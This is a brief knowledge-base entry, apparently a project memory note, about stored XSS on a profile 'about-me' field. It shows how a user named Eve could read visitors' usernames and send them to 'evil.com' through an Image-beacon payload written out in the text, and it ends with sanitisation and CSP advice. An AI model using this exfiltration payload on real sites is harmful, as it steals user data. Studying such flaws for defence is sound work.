---
name: Username discovery via stored XSS
description: Eve can discover the usernames of visitors to her profile by injecting JavaScript that reads the displayed username element and exfiltrates it to her server.
type: project
category: common_pitfall
keywords:
  - "stored XSS username theft"
  - "profile about-me script"
  - "Eve exfiltration"
  - "friendly.com username element"
  - "username leakage"
usage_scenarios:
  - "Identify visitor usernames via profile XSS"
  - "Evaluate privacy impact of stored XSS"
---
Eve can embed a `<script>` tag in her **about‑me** field. When a logged‑in user visits her profile, the script executes in the same origin, reads the DOM element that displays the victim’s username (e.g., `document.querySelector('#username').textContent`), and sends it to an attacker‑controlled server (e.g., via `new Image().src = 'https://evil.com/collect?user=' + encodeURIComponent(username)`).

**Why:** The platform renders user‑provided HTML without sanitisation, allowing arbitrary JavaScript to run in the victim’s browser and access any visible DOM data, including the displayed username.

**How to apply:** Treat any user‑generated HTML fields as untrusted; enforce content sanitisation or a strict CSP that blocks inline scripts to prevent this privacy breach.
